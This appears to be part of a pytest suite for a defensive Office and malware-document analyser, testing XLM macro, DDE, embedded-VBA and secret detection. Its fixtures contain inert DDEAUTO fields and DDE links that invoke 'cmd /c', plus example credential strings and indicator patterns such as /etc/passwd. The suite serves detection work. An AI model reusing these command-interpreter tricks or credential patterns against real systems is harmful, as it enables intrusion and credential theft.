    """One question, one computation: three containers, one detail."""
    xls = _xls(write, [(2, 0x01, 0x0040), _WORKSHEET], [_biff_name(builtin=0x01)])
    xlsm = analyse(write("b.xlsm", _xlsm([("veryHidden", True), ("visible", False)], ["_xlnm.Auto_Open"])))
    xlsb = analyse(write("b.xlsb", _xlsm([("veryHidden", True), ("visible", False)], ["_xlnm.Auto_Open"],
                                          binary=True)))
    details = {key: {_xlm(r)[key]["detail"] for r in (xls, xlsm, xlsb)}
               for key in ("xlm_macro_sheet", "xlm_auto_open")}
    assert all(len(d) == 1 for d in details.values())


def test_a_broken_xlsb_record_is_said_and_not_fatal():
    problems = []
    sheets, names = xlm_module._biff12(_brt(0x009C, b"\x00" * 8)[:-3], problems)
    assert any("runs past the end" in p for p in problems)


def test_the_formulas_never_reach_the_report(write):
    report = analyse(write("book.xlsm", _xlsm([("veryHidden", True)], ["_xlnm.Auto_Open"])))
    text = json.dumps(report.to_dict(), default=str)
    assert "formula_marker_4410" not in text


def test_an_xlsb_record_longer_than_255_bytes_is_read(write):
    """A 301 byte record: its size takes a second varint byte, of 2. A
    decoder that kept the first byte's continuation bit would read 429 and
    lose step; with an odd second byte the two happen to agree, which is
    why the length here is chosen and not round."""
    report = analyse(write("book.xlsb", _xlsm([("visible", True)], ["Auto_Open" + "x" * 135],
                                               binary=True)))
    assert "xlm_auto_open" in _xlm(report)


# DDE links in .xlsb, and the OOXML field reader made linear

_EXTERNAL_LINK_REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink"


def _xlsb_link(sbt, server, topic, target="externalLinks/externalLink1.bin",
               member="xl/externalLinks/externalLink1.bin", rel_type=_EXTERNAL_LINK_REL):
    wide = lambda text: struct.pack("<I", len(text)) + text.encode("utf-16-le")
    body = _brt(0x0168, struct.pack("<H", sbt) + wide(server) + wide(topic)) + _brt(0x0169, b"")
    parts = [("[Content_Types].xml", b"<Types/>" + b" " * 100),
             ("xl/workbook.bin", _brt(0x0083, b"") + b"\x00" * 64),
             ("xl/_rels/workbook.bin.rels",
              f'<Relationships><Relationship Id="rId9" Type="{rel_type}" '
              f'Target="{target}"/></Relationships>'.encode()),
             (member, body)]
    return _zip_bytes(parts)


def test_an_xlsb_dde_link_to_a_command_interpreter_is_found(write):
    report = analyse(write("book.xlsb", _xlsb_link(1, "cmd", "/c topic_marker_3307")))
    finding = _ooxml_findings(report)["ooxml_dde_command"]

    assert finding["discriminator"] == "ddeLink"
    assert "topic_marker_3307" not in json.dumps(report.to_dict(), default=str)
    assert at_gate(report, "medium")


def test_an_xlsb_link_to_a_workbook_is_not_dde(write):
    report = analyse(write("book.xlsb", _xlsb_link(0, "C:\\books\\q.xlsb", "Sheet1")))
    assert not {"ooxml_dde", "ooxml_dde_command"} & set(_ooxml_findings(report))


def test_an_xlsb_dde_link_is_found_through_its_relationship(write):
    """OPC names are the author's. An absolute target, to a part with no
    `externalLink` in its name, is still the external link."""
    report = analyse(write("book.xlsb", _xlsb_link(1, "cmd", "x", target="/data/q.bin",
                                                     member="data/q.bin")))
    assert "ooxml_dde_command" in _ooxml_findings(report)


def test_a_broken_xlsb_link_record_is_not_fatal():
    problems = []
    body = _brt(0x0168, struct.pack("<H", 1) + struct.pack("<I", 3) + "cmd".encode("utf-16-le"))
    assert xlm_module.dde_servers(body[:-2], problems) == []
    assert problems


def test_relationship_targets_resolve_like_opc():
    resolve = archives_module._resolve_part
    assert resolve("xl/_rels/workbook.bin.rels", "externalLinks/e.bin") == "xl/externalLinks/e.bin"
    assert resolve("xl/_rels/workbook.bin.rels", "/data/e.bin") == "data/e.bin"
    assert resolve("xl/_rels/workbook.bin.rels", "../e.bin") == "e.bin"


def test_a_part_of_many_tiny_instruction_pieces_is_read_in_linear_time(tmp_path):
    """Before v0.6.5 each piece was appended to a string, which is
    quadratic: 5 MiB of pieces took 10.5 s, and a part may be 8 MiB."""
    pieces = b"".join(b"<w:instrText>" + b"x" * 40 + b"</w:instrText>" for _ in range(150000))
    part = tmp_path / "document.xml"
    part.write_bytes(b'<w:fldChar w:fldCharType="begin"/>' + pieces)
    started = time.perf_counter()
    archives_module.dde_fields([{"path": str(part), "inside": "word/document.xml"}])
    assert time.perf_counter() - started < 5


def test_ooxml_fields_nest_only_so_deep(tmp_path, monkeypatch):
    """Every open field holds a stack entry, so nesting is capped. A field
    past the cap is not read; one inside it is."""
    monkeypatch.setattr(archives_module, "_MAX_FIELD_NESTING", 2)
    begin = '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
    end = '<w:r><w:fldChar w:fldCharType="end"/></w:r>'
    dde = '<w:r><w:instrText>DDEAUTO cmd "/c x"</w:instrText></w:r>'
    shallow, deep = tmp_path / "a.xml", tmp_path / "b.xml"
    shallow.write_text(begin + begin + dde + end + end, encoding="utf-8")
    deep.write_text(begin + begin + begin + dde + end + end + end, encoding="utf-8")
    read = lambda path: archives_module.dde_fields([{"path": str(path), "inside": "x.xml"}])
    assert [f["field"] for f in read(shallow)["fields"]] == ["DDEAUTO"]
    assert read(deep)["fields"] == []


def test_a_doc_field_past_the_nesting_cap_is_not_read_as_its_parent(monkeypatch):
    """In v0.6.2 a field too deep to read had its text credited to the field
    around it, so it was read anyway, and the note never fired."""
    monkeypatch.setattr(msdoc_module, "_MAX_NESTING", 2)
    deep, notes = msdoc_module.fields('\x13\x13\x13 DDEAUTO cmd /c x\x15\x15\x15')
    shallow, quiet = msdoc_module.fields('\x13\x13 DDEAUTO cmd /c x\x15\x15')

    assert deep == [] and any("nested deeper than 2" in n for n in notes)
    assert [f["field"] for f in shallow] == ["DDEAUTO"] and quiet == []


def test_a_field_after_one_past_the_cap_is_read(tmp_path, monkeypatch):
    """Skipping a field too deep to read must end when it closes, or every
    field after it in the part goes unread."""
    monkeypatch.setattr(archives_module, "_MAX_FIELD_NESTING", 1)
    begin = '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
    end = '<w:r><w:fldChar w:fldCharType="end"/></w:r>'
    dde = '<w:r><w:instrText>DDEAUTO cmd "/c x"</w:instrText></w:r>'
    part = tmp_path / "a.xml"
    part.write_text(begin + begin + end + end + begin + dde + end, encoding="utf-8")
    found = archives_module.dde_fields([{"path": str(part), "inside": "x.xml"}])["fields"]
    assert [f["field"] for f in found] == ["DDEAUTO"]


def test_only_external_link_parts_are_read_for_dde_links(write):
    """A DDE-shaped record in a part some other relationship points at is
    not an external link, and Excel would not treat it as one."""
    report = analyse(write("book.xlsb", _xlsb_link(1, "cmd", "x", rel_type=_SHEET_REL)))
    assert not {"ooxml_dde", "ooxml_dde_command"} & set(_ooxml_findings(report))


# PowerPoint 97-2003: compound files inside the presentation stream
#
# Checked during development against the oletools .ppt files: the VBA in
# sample_with_vba.ppt matches olevba by SHA-256, and every embedded object
# file reports its package.

def _ppt_record(kind, body, instance=0, container=False):
    packed = (instance << 4) | (0x0F if container else 0)
    return struct.pack("<HHI", packed, kind, len(body)) + body


def _ppt_object(inner, compress=True, end_marker=False, declared=None):
    if not compress:
        return _ppt_record(0x1011, inner, instance=0)
    packer = zlib.compressobj()
    # PowerPoint leaves the stream without its end marker.
    data = packer.compress(inner) + packer.flush(zlib.Z_FINISH if end_marker else zlib.Z_SYNC_FLUSH)
    size = len(inner) if declared is None else declared
    return _ppt_record(0x1011, struct.pack("<I", size) + data, instance=1)


def _ppt(*records, extra=None):
    document = _ppt_record(0x03E8, b"".join(records), container=True)
    tree = {"PowerPoint Document": document, "Current User": b"\x00" * 64}
    tree.update(extra or {})
    return _cfb(tree)[0]


def _project_bin(modules):
    return _cfb({"PROJECT": b"Module=Module1\r\n", "VBA": _vba_storage(modules)})[0]


def test_a_vba_project_inside_a_presentation_is_read(write):
    blob = _ppt(_ppt_object(_project_bin({"Module1": (_DROPPER.replace("Document_Open", "AutoOpen"),
                                                       "procedural")})))
    report = analyse(write("deck.ppt", blob))

    assert _ole(report)["kind"] == "powerpoint"
    assert _ole(report)["vba_project"] == "PowerPoint Document, object 1"
    assert _ole_findings(report)["ole_macros"]["discriminator"] == "powerpoint"
    assert "vba_autorun_execution" in _vba_findings(report)


def test_a_package_inside_a_presentation_is_found(write):
    package = _cfb({"\x01Ole10Native": b"n" * 600, "\x01CompObj": b"c" * 80})[0]
    report = analyse(write("deck.ppt", _ppt(_ppt_object(package))))
    assert _ole_findings(report)["ole_embedded_package"]["evidence"][0]["value"] == 1


@pytest.mark.parametrize("compress, end_marker", [(True, False), (True, True), (False, False)])
def test_objects_are_read_however_they_were_stored(write, compress, end_marker):
    """Compressed without an end marker, as PowerPoint writes them; with one;
    and stored as they are."""
    package = _cfb({"\x01Ole10Native": b"n" * 600})[0]
    report = analyse(write("deck.ppt", _ppt(_ppt_object(package, compress, end_marker))))
    assert "ole_embedded_package" in _ole_findings(report)
    assert _structural(_ole(report)["parse_errors"]) == []


def test_an_object_declaring_more_than_the_cap_is_bounded(write):
    """The declared size is a field in the file. A small zlib stream of
    zeros inflates to anything it likes."""
    bomb = _ppt_object(b"\x00" * 40_000_000)
    tracemalloc.start()
    data = ole_module.describe(_ppt(bomb), {**DEFAULT_CONFIG, "ppt_max_object_bytes": 1048576})
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()

    assert any("declares 40000000 bytes" in n for n in data["parse_errors"])
    assert peak < 64 * 1048576


def test_an_object_that_inflates_short_says_so(write):
    package = _cfb({"\x01Ole10Native": b"n" * 600})[0]
    data = ole_module.describe(_ppt(_ppt_object(package, declared=len(package) + 5000)))
    assert any("inflates to" in n for n in data["parse_errors"])


def test_an_object_that_does_not_inflate_is_said(write):
    data = ole_module.describe(_ppt(_ppt_record(0x1011, struct.pack("<I", 100) + b"not zlib", 1)))
    assert any("does not inflate" in n for n in data["parse_errors"])


def test_an_object_that_is_not_a_compound_file_is_ignored(write):
    data = ole_module.describe(_ppt(_ppt_object(b"just bytes" * 50)))
    assert data["ppt"]["objects"] == 0


def test_presentation_containers_nest_only_so_deep(write):
    record = _ppt_object(_cfb({"\x01Ole10Native": b"n" * 600})[0])
    for _ in range(40):
        record = _ppt_record(0x0FF0, record, container=True)
    data = ole_module.describe(_ppt(record))
    assert any("nested deeper than 32" in n for n in data["parse_errors"])


def test_the_object_count_is_capped(write):
    package = _ppt_object(_cfb({"\x01Ole10Native": b"n" * 600})[0])
    data = ole_module.describe(_ppt(*[package] * 6), {**DEFAULT_CONFIG, "ppt_max_objects": 3})

    assert data["ppt"]["objects"] == 3
    assert any("more than 3 embedded objects" in n for n in data["parse_errors"])


def test_a_presentation_inside_a_presentation_is_not_opened(write):
    """One level down and no further: nesting is a recursion on request."""
    package = _cfb({"\x01Ole10Native": b"n" * 600})[0]
    inner = _ppt(_ppt_object(package))
    data = ole_module.describe(_ppt(_ppt_object(inner)))
    assert data["packages"] == 0


def test_an_encrypted_presentation_says_so(write):
    """PowerPoint marks one with an EncryptedSummary stream, and the records
    after that are ciphertext, so they are not walked."""
    blob = _ppt(_ppt_object(_cfb({"\x01Ole10Native": b"n" * 600})[0]),
                extra={"EncryptedSummary": b"e" * 600})
    report = analyse(write("deck.ppt", blob))

    assert "ole_encrypted" in _ole_findings(report)
    assert "ole_embedded_package" not in _ole_findings(report)


def test_the_presentation_reader_agrees_with_olevba(write):
    olevba = pytest.importorskip("oletools.olevba")
    source = _SHELL_ONLY * 3
    path = write("deck.ppt", _ppt(_ppt_object(_project_bin({"Module1": (source, "procedural")}))))
    ours = {m["name"]: m["sha256"] for m in _vba(analyse(path))["modules"]}
    parser = olevba.VBA_Parser(str(path))
    theirs = {stream.rsplit("/", 1)[-1]: hashlib.sha256(code.encode("cp1252")).hexdigest()
              for _, stream, _, code in parser.extract_macros()}
    parser.close()
    assert ours == theirs


def test_a_container_claiming_more_than_its_parent_holds_is_clipped():
    """A child's length is a field in the file. Walking it past the end of
    the stream reads headers out of nothing."""
    package = _ppt_object(_cfb({"\x01Ole10Native": b"n" * 600})[0])
    liar = struct.pack("<HHI", 0x000F, 0x0FF0, 0x7FFFFFFF) + package
    data = ole_module.describe(_cfb({"PowerPoint Document": liar})[0])
    assert data["ppt"]["objects"] == 1


def test_literals_are_read_on_word_boundaries_only():
    """P-code is a run of 16-bit words and strings are padded to keep it so.
    A length and text that only line up at an odd offset are not a literal."""
    pcode = _pcode(1, bodies=[b"\x00" + struct.pack("<H", 4) + b"abcd" + b"\x00"])
    assert vba_module.pcode_literals(pcode, 0xAF) == []


# v0.6.8: the hardening sweep. Each test holds one cost an author could
# multiply, found by reading the readers after fuzzing found no crashes.

def test_a_module_of_attribute_lines_is_counted_in_linear_time():
    """Popping header lines from the front of a list shifts it every time:
    a 2 MiB module of attributes took 0.8 s, and the cap is 4 MiB."""
    started = time.perf_counter()
    vba_module.source_lines("Attribute VB_x = 1\r\n" * 200000)
    assert time.perf_counter() - started < 1


def test_checking_compiled_strings_is_bounded():
    """4,096 strings each searched across a 4 MiB source took 8.9 s."""
    rng = random.Random(1)
    body = "".join(rng.choice("abcdefghij ") for _ in range(4_000_000))
    literals = [f"zz{n:05d}" for n in range(4096)]
    source = 'Attribute VB_Name = "M"\r\n' + body + "\r\n" + "\r\n".join(
        f'x = "{literal}"' for literal in literals)
    low, _, _ = vba_module.source_lines(source)
    started = time.perf_counter()
    assert vba_module.stomped(low, source, literals) is None
    assert time.perf_counter() - started < 3


def test_strings_the_tokenizer_misses_are_searched_a_bounded_number_of_times():
    """A `Rem` comment is not tokenized, so it falls back to a search, and
    those are capped. Past the cap the check says it came back short."""
    source = 'Attribute VB_Name = "M"\r\n' + "".join(f"Rem note {n:04d}\r\n" for n in range(100))
    low, _, _ = vba_module.source_lines(source)
    found = [f" note {n:04d}" for n in range(10)]
    assert vba_module.stomped(low, source, found) is None
    problems = []
    many = [f" note {n:04d}" for n in range(100)]
    assert vba_module.stomped(low, source, many, problems) is None
    assert any("could be checked" in p for p in problems)


def test_the_source_is_tokenized_as_vba_writes_it():
    strings = vba_module.source_strings('MsgBox "say ""hi"" now" \' tail\r\nx = "a" & "b"')
    assert strings == {"say \"hi\" now", " tail", "a", "b"}


def test_one_workbook_named_by_many_relationship_files_is_read_once(write):
    """Member names compare without case, so `workbook.xml.rels` and its
    case variants all describe one workbook. Each was read in full again:
    forty took 11 s and reported one macro sheet forty times."""
    rel = (f'<Relationships><Relationship Id="rId1" Type="{_MACROSHEET_REL}" '
           'Target="macrosheets/sheet1.xml"/></Relationships>').encode()
    parts = {"xl/workbook.xml": b'<workbook><sheets><sheet name="M" sheetId="1" r:id="rId1"/>'
                                b'</sheets></workbook>'}
    for variant in ("workbook", "Workbook", "WORKBOOK", "WorkBook", "wORKBOOK"):
        parts[f"xl/_rels/{variant}.xml.rels"] = rel
    found = xlm_module.from_parts(parts.get, list(parts))
    assert len(found["macro_sheets"]) == 1


def test_one_external_link_named_twice_is_one_link(write):
    blob = _xlsb_link(1, "cmd", "x")
    with zipfile.ZipFile(io.BytesIO(blob)) as source:
        parts = [(name, source.read(name)) for name in source.namelist()]
    rels = (f'<Relationships><Relationship Id="rId8" Type="{_EXTERNAL_LINK_REL}" '
            'Target="externalLinks/externalLink1.bin"/><Relationship Id="rId9" '
            f'Type="{_EXTERNAL_LINK_REL}" Target="/xl/externalLinks/externalLink1.bin"/>'
            '</Relationships>').encode()
    parts = [(n, rels if n.endswith("workbook.bin.rels") else d) for n, d in parts]
    report = analyse(write("book.xlsb", _zip_bytes(parts)))
    assert _ooxml_findings(report)["ooxml_dde_command"]["evidence"][0]["value"] == 1


def test_presentation_objects_are_never_held_together(write):
    """Thirty two objects of 8 MiB of zeros, 266 KiB on disk, held 264 MiB
    when they were returned as a list."""
    inner = _cfb({"\x01Ole10Native": b"n" * 600})[0] + b"\x00" * (8 * 1048576)
    blob = _ppt(*[_ppt_object(inner)] * 32)
    tracemalloc.start()
    data = ole_module.describe(blob)
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()

    assert peak < 64 * 1048576
    assert any("past 67108864 bytes in all" in n for n in data["parse_errors"])


# v0.7.0: two corpus runs compared by content

def _run(records, rate=None, keys=None, selection=None):
    """A corpus result with the given (sha, severity, keys, family) records."""
    out = {"files": {"benign": len(records)}, "gate": {"false_positive_rate": rate},
           "keys": keys or {}, "per_file": [
               {"label": "benign", "sha256": sha * 8, "severity": severity, "keys": list(found),
                "members": 0, "family": family} for sha, severity, found, family in records]}
    if selection:
        out["selected_extensions"] = selection
    return out


def test_a_diff_finds_what_changed_what_arrived_and_what_left():
    old = _run([("a" * 8, "info", [], "pdf"), ("b" * 8, "low", ["yara_match"], "pdf"),
                ("c" * 8, "info", [], "ooxml")])
    new = _run([("a" * 8, "info", [], "pdf"), ("b" * 8, "info", [], "pdf"),
                ("d" * 8, "medium", ["entropy_hotspot"], "pdf")])
    result = diff_module.compare(old, new)

    assert [c["sha256"][:8] for c in result["changed"]] == ["bbbbbbbb"]
    assert result["changed"][0]["keys_removed"] == ["yara_match"]
    assert result["added"]["files"] == 1 and result["added"]["gated"] == 1
    assert result["removed"]["files"] == 1 and result["removed"]["families"] == {"ooxml": 1}


def test_a_diff_counts_copies_as_files():
    """Two copies of one content are two files, as in every corpus rate,
    and losing one of them is a file removed."""
    old = _run([("a" * 8, "info", [], "pdf")] * 2)
    new = _run([("a" * 8, "info", [], "pdf")])
    result = diff_module.compare(old, new)
    assert result["files"] == [2, 1] and result["removed"]["files"] == 1


def test_newly_held_files_come_first():
    old = _run([("a" * 8, "medium", ["x"], "pdf"), ("b" * 8, "info", [], "pdf"),
                ("c" * 8, "info", [], "pdf")])
    new = _run([("a" * 8, "info", [], "pdf"), ("b" * 8, "low", ["y"], "pdf"),
                ("c" * 8, "medium", ["z"], "pdf")])
    result = diff_module.compare(old, new)
    lines = diff_module.render(result).splitlines()

    assert result["newly_gated"] == 1 and result["no_longer_gated"] == 1
    assert [line.strip()[:4] for line in lines if line.startswith("    ")][:3] == ["cccc", "aaaa", "bbbb"]


def test_the_diff_says_when_two_runs_looked_at_different_files():
    old = _run([("a" * 8, "info", [], "pdf")], selection=[".pdf"])
    new = _run([("a" * 8, "info", [], "pdf")], selection=[".pdf", ".docx"])
    assert "selections differ: .pdf -> .pdf, .docx" in diff_module.render(diff_module.compare(old, new))


def test_a_long_list_of_changes_is_cut_and_says_so():
    old = _run([(f"{n:08x}", "info", [], "pdf") for n in range(30)])
    new = _run([(f"{n:08x}", "low", ["k"], "pdf") for n in range(30)])
    text = diff_module.render(diff_module.compare(old, new), show=5)
    assert "and 25 more; the JSON has every one" in text


@pytest.mark.parametrize("change, code", [
    ("newly held", cli.EXIT_FINDINGS), ("added held", cli.EXIT_FINDINGS),
    ("released", cli.EXIT_CLEAN), ("quiet", cli.EXIT_CLEAN)])
def test_the_diff_fails_ci_only_on_new_flags(tmp_path, capsys, change, code):
    base = [("a" * 8, "info", [], "pdf"), ("b" * 8, "medium", ["x"], "pdf")]
    later = {
        "newly held": [("a" * 8, "medium", ["x"], "pdf"), ("b" * 8, "medium", ["x"], "pdf")],
        "added held": base + [("c" * 8, "medium", ["x"], "pdf")],
        "released": [("a" * 8, "info", [], "pdf"), ("b" * 8, "info", [], "pdf")],
        "quiet": base}[change]
    old, new = tmp_path / "old.json", tmp_path / "new.json"
    old.write_text(json.dumps(_run(base)), encoding="utf-8")
    new.write_text(json.dumps(_run(later)), encoding="utf-8")
    assert cli.main(["diff", str(old), str(new), "--fail-on-new-flags"]) == code
    assert cli.main(["diff", str(old), str(new)]) == cli.EXIT_CLEAN


@pytest.mark.parametrize("content, message", [
    ('{"files": {}, "gate": {}}', "without --per-file"),
    ('{"labels": {"benign": []}, "version": 1}', "not a corpus result"),
    ("not json", "not JSON"),
])
def test_an_input_that_cannot_be_compared_is_a_usage_error(tmp_path, capsys, content, message):
    bad, good = tmp_path / "bad.json", tmp_path / "good.json"
    bad.write_text(content, encoding="utf-8")
    good.write_text(json.dumps(_run([])), encoding="utf-8")
    assert cli.main(["diff", str(bad), str(good)]) == cli.EXIT_USAGE
    assert message in capsys.readouterr().err


def test_a_diff_of_two_real_runs_carries_hashes_and_no_names(tmp_path):
    """End to end through the corpus command: a file renamed between runs is
    the same file, a file added is added, and nothing names either."""
    benign = tmp_path / "benign"
    benign.mkdir()
    (benign / "first.bin").write_bytes(b"ordinary content one" * 40)
    first = tmp_path / "one.json"
    assert cli.main(["corpus", str(tmp_path), "--per-file", "--json", str(first), "-q"]) == cli.EXIT_CLEAN
    (benign / "first.bin").rename(benign / "renamed.bin")
    (benign / "second.bin").write_bytes(b"ordinary content two" * 40)
    second = tmp_path / "two.json"
    assert cli.main(["corpus", str(tmp_path), "--per-file", "--json", str(second), "-q"]) == cli.EXIT_CLEAN

    out = tmp_path / "diff.json"
    assert cli.main(["diff", str(first), str(second), "--json", str(out)]) == cli.EXIT_CLEAN
    result = json.loads(out.read_text(encoding="utf-8"))
    assert result["changed"] == [] and result["added"]["files"] == 1
    text = out.read_text(encoding="utf-8")
    assert "renamed" not in text and "first" not in text and str(tmp_path) not in text


def test_a_diff_counts_a_copy_arriving_as_a_file_added():
    old = _run([("a" * 8, "info", [], "pdf")])
    new = _run([("a" * 8, "info", [], "pdf")] * 3)
    assert diff_module.compare(old, new)["added"]["files"] == 2


def test_a_severity_change_with_the_same_keys_is_a_change():
    """What a release that raises a key's severity looks like: the same
    findings on the same file, and the file newly held at the gate."""
    old = _run([("a" * 8, "low", ["vba_auto_exec"], "ooxml")])
    new = _run([("a" * 8, "medium", ["vba_auto_exec"], "ooxml")])
    result = diff_module.compare(old, new)

    assert result["changed"][0]["severity"] == ["low", "medium"]
    assert result["newly_gated"] == 1


# v0.7.1: long runs read in full, a token at a time

def _long_document(wide=False):
    """One unbroken printable run of 30 KB, like an OOXML part: indicators
    spread through it, a secret 20 KB in, and one token too long to keep."""
    rng = random.Random(7)
    words = [b"lorem", b"ipsum", b"<w:t>", b"</w:t>", b'"quoted"', b"dolor"]
    pieces = []
    for n in range(2600):
        pieces.append(rng.choice(words))
        if n == 300:
            pieces.append(b"https://early.example/a")
        if n == 1500:
            pieces.append(b"10.20.30.40")
        if n == 1800:
            pieces.append(b"AKIA" + b"QRSTUVWXYZ234567")
        if n == 2200:
            pieces.append(b"=" + b"z" * 3000 + b"=https://inside-a-blob.example/x")
        if n == 2500:
            pieces.append(b"https://late.example/report")
    text = b" ".join(pieces)
    body = b"\x00" + (b"".join(bytes([c, 0]) for c in text) if wide else text) + b"\x00"
    return body


def _strings_summary(data):
    return {key: data.get(key) for key in (
        "urls", "ipv4", "indicators_fragments", "tokens_cut", "over_length",
        "ascii_count", "wide_count", "secrets")}


@pytest.mark.parametrize("wide", [False, True])
def test_indicators_deep_in_a_long_run_are_found(write, wide):
    """A run is no longer read only to its first `strings_max_length` bytes:
    the URL 25 KB in and the address in the middle are both found."""
    data = _strings(write("part.xml", _long_document(wide)))

    assert "https://early.example/a" in data["urls"]
    assert "https://late.example/report" in data["urls"]
    assert "10.20.30.40" in data["ipv4"]
    assert data["tokens_cut"] == 1


@pytest.mark.parametrize("wide", [False, True])
def test_long_runs_read_the_same_whatever_the_chunk_size(write, wide):
    """The property this extractor exists to keep, now through blocks,
    carried tokens and a dropped tail."""
    path = write("part.xml", _long_document(wide))
    results = [_strings_summary(_strings(path, config={**DEFAULT_CONFIG, "read_chunk_bytes": size}))
               for size in (1, 3, 7, 1000, 1 << 20)]
    assert all(result == results[0] for result in results[1:])


def test_a_secret_deep_in_a_long_run_is_found_at_its_offset(write):
    body = _long_document()
    data = _strings(write("part.xml", body))
    offsets = [c["offset"] for c in data["secrets"]["candidates"]]
    assert body.index(b"AKIAQRSTUVWXYZ234567") in offsets


def test_a_long_part_no_longer_comes_back_short(write):
    """On a real document corpus, 1,417 of 3,975 files and parts said they
    came back short because a run passed the ceiling. A run past the ceiling
    is read in full now, so it says nothing unless a token was cut."""
    text = b"\x00" + b" ".join(b"word%d" % n for n in range(4000)) + b"\x00"
    data = _strings(write("part.xml", text))
    assert data["over_length"] == 1
    assert data["tokens_cut"] == 0
    assert not data.get("parse_errors")


def test_one_enormous_token_is_read_in_bounded_memory(write):
    """Twenty megabytes with no break in it: read up to the ceiling, the
    rest passed over without being held."""
    path = write("blob.txt", b"\x00https://head.example/x=" + b"A" * 20_000_000 + b"\x00")
    tracemalloc.start()
    # Without `written.py`, which keeps text to read it, up to a limit of its own.
    data = _strings(path, {**DEFAULT_CONFIG, "written_families": []})
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()

    assert data["tokens_cut"] == 1
    assert peak < 32 * 1048576


# The pre-filters added in v0.7.1 are exact, or they are a hole. Each rule
# and pattern is given an example match here, and the example has to contain
# one of that rule's hints, or the rule would be skipped on exactly the text
# it exists for.

_SECRET_EXAMPLES = {
    "aws_access_key_id": "AKIAQRSTUVWXYZ234567",
    "github_token": "ghp_" + "a1B2" * 9,
    "github_fine_grained_token": "github_pat_" + "a1B2_" * 13,
    "gitlab_token": "glpat-" + "a1B2c3D4e5F6g7H8i9J0",
    "slack_token": "xoxb-1234567890-abcdefghij",
    "slack_webhook": "https://hooks.slack.com/services/T0001/B0002/abcdefXYZ123",
    "stripe_live_key": "sk_live_" + "a1B2c3D4e5F6g7H8i9J0",
    "google_api_key": "AIza" + "a1B2c3D4e5F6g7H8i9J0a1B2c3D4e5F6g7H",
    "openai_key": "sk-proj-" + "a1B2c3D4e5F6g7H8i9J0",
    "npm_token": "npm_" + "a1B2" * 9,
    "pypi_token": "pypi-AgEIcHlwaS5vcmc" + "a1B2c3D4e5F6g7H8",
    "sendgrid_key": "SG." + "a" * 22 + "." + "b" * 43,
    "telegram_bot_token": "123456789:AA" + "a1B2" * 8,
    "twilio_key": "SK" + "0123456789abcdef" * 2,
    "azure_storage_key": "AccountKey=" + "a1B2+/" * 11,
    "json_web_token": "eyJhbGciOiJIUzI1.eyJzdWIiOiIxMjM0.SflKxwRJSMeKKF2QT4",
    "private_key_block": "-----BEGIN RSA PRIVATE KEY-----",
}


def test_every_secret_rule_has_hints_its_matches_must_contain():
    assert len(secrets_module._KNOWN_HINTS) == len(secrets_module._KNOWN_RULES)
    assert {name for name, _ in secrets_module._KNOWN_RULES} == set(_SECRET_EXAMPLES)
    for (name, pattern), hints in zip(secrets_module._KNOWN_RULES, secrets_module._KNOWN_HINTS):
        example = _SECRET_EXAMPLES[name]
        assert pattern.search(example), name
        assert any(hint in example for hint in hints), name


@pytest.mark.parametrize("name", sorted(_SECRET_EXAMPLES))
def test_every_secret_rule_still_fires_through_its_hint(name):
    found = secrets_module.scan(" " + _SECRET_EXAMPLES[name] + " ")
    assert name in {c.rule for c in found}


@pytest.mark.parametrize("name, example", [
    ("urls", "see https://example.org/a"),
    ("emails", "mail a.person@example.org now"),
    ("ipv4", "host 192.168.4.20 up"),
    ("registry_paths", r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run"),
    ("registry_paths", r"HKEY_CURRENT_USER\Software\x"),
    ("mutexes", r"Global\SomeMutexName"),
    ("windows_paths", r"C:\Windows\System32\cmd.exe"),
    ("unix_paths", " /etc/passwd"),
])
def test_every_indicator_pattern_has_a_hint_its_matches_contain(name, example):
    assert strings_module.IOC_PATTERNS[name].search(example)
    assert any(hint in example for hint in strings_module._IOC_HINTS[name])
    assert set(strings_module._IOC_HINTS) == set(strings_module.IOC_PATTERNS)


def test_reading_whole_parts_costs_little_more_than_reading_their_heads(write):
    """v0.7.0 read the first kilobyte of each run; v0.7.1 reads all of it,
    and on 19 MiB of XML-like text took 2.2 s where v0.7.0 took 1.9 s.
    Held loosely here, so a regression of the kind the hints fixed (13 s
    before them) fails and an ordinary slow machine does not."""
    rng = random.Random(1)
    words = [b"lorem", b"<w:t>", b"</w:t>", b"ipsum", b'"x"', b"dolor"]
    path = write("part.xml", b" ".join(rng.choice(words) for _ in range(900_000)))
    started = time.perf_counter()
    _strings(path)
    assert time.perf_counter() - started < 6


@pytest.mark.parametrize("tail", [b"Q\x01rest", b"Q"])
def test_a_long_wide_run_does_not_take_the_half_pair_after_it(write, tail):
    """A UTF-16 run is (printable, NUL) pairs. A printable byte after the
    last pair, mid-file or at the very end, is not part of the run, and in
    small chunks the long run is handed over through the streaming path. The
    file is larger than `header_bytes`, which is always one chunk."""
    text = b" ".join(b"word%d" % n for n in range(3000)) + b" https://end.example/x"
    body = b"\x00" + b"".join(bytes([c, 0]) for c in text) + tail
    data = _strings(write("w.bin", body), config={**DEFAULT_CONFIG, "read_chunk_bytes": 97})
    assert "https://end.example/x" in data["urls"]
    assert not any(url.endswith("Q") for url in data["urls"])


def test_a_secret_after_a_cut_token_keeps_its_offset(write):
    """Passing over the rest of a cut token moves the reading position, and
    an offset reported after it has to have moved with it."""
    body = (b"\x00lead =" + b"z" * 5000 + b" then AKIAQRSTUVWXYZ234567 tail"
            + b" pad" * 300 + b"\x00")
    data = _strings(write("a.bin", body))
    offsets = [c["offset"] for c in data["secrets"]["candidates"] if c["rule"] == "aws_access_key_id"]
    assert offsets == [body.index(b"AKIAQRSTUVWXYZ234567")]


@pytest.mark.parametrize("name", ["password", "secret", "api_key", "access_key",
                                  "auth_token", "client_secret", "private_key", "credential"])
def test_every_context_name_still_reaches_the_context_tier(name):
    found = secrets_module.scan(f"{name} = Xq9vT2mWp7Lk4Rz8Nb")
    assert "assigned_to_secret_name" in {c.rule for c in found}


# Three chunk-size dependencies a fuzzer found in the first v0.7.1, each now
# held at every chunk size from one byte up. Two of them came from the long
# run path; the third was older, and hidden while that path threw text away.

def _strings_direct(data, chunk, config):
    extractor = extractors_module.StringsExtractor()
    extractor.begin(Path("x"), {}, config)
    for start in range(0, len(data), chunk):
        extractor.feed(data[start:start + chunk])
    return extractor.finish(Path("x"), {}, config)


